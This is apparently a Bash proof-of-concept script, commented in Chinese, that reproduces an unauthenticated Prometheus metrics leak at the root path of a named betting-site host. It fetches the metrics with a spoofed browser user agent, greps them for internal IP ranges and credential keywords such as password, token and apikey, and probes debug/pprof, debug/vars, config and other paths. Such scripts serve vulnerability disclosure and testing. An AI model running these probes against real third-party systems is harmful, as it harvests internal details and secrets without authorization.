#!/usr/bin/env bash
# drc-orange.betika.com 根路径未鉴权 Prometheus 指标 —— 复现脚本
# 用法: ./poc.sh https://drc-orange.betika.com
set -u
B="${1:-https://drc-orange.betika.com}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
OUT=drc_metrics.txt

# ① 一发定性：根路径，不是 /metrics
curl -sk --noproxy '*' -A "$UA" -D headers.txt "$B/" -o "$OUT"
echo "--- headers ---"; head -5 headers.txt
echo "--- size ---"; wc -l "$OUT"; wc -c "$OUT"

# ② 关键指标
grep -E '^# HELP' "$OUT" | awk '{print $3}' | sort -u
grep -E '^go_info|^process_start_time_seconds|^promhttp_metric_handler_requests_total' "$OUT"

# ③ 敏感性快筛：内网段 / 凭据关键词
grep -Eic '10\.[0-9]+\.[0-9]+\.[0-9]+|192\.168\.|172\.(1[6-9]|2[0-9]|3[01])\.|password|passwd|secret|token|apikey|api_key|hostname' "$OUT" \
  && echo "[!] 命中敏感关键词，逐条人工确认" || echo "[+] 仅默认指标，无敏感字段"

# ④ 阴性对照：其它路径应为 Go 默认 404
for p in metrics debug/pprof/ debug/vars health healthz version config; do
  curl -sk --noproxy '*' -A "$UA" -o /dev/null -w "/$p %{http_code} %{size_download}\n" "$B/$p"
done

# 判据: HTTP/2 200 + content-type: text/plain; version=0.0.4 + 正文含 go_info{version="go1.26.3"}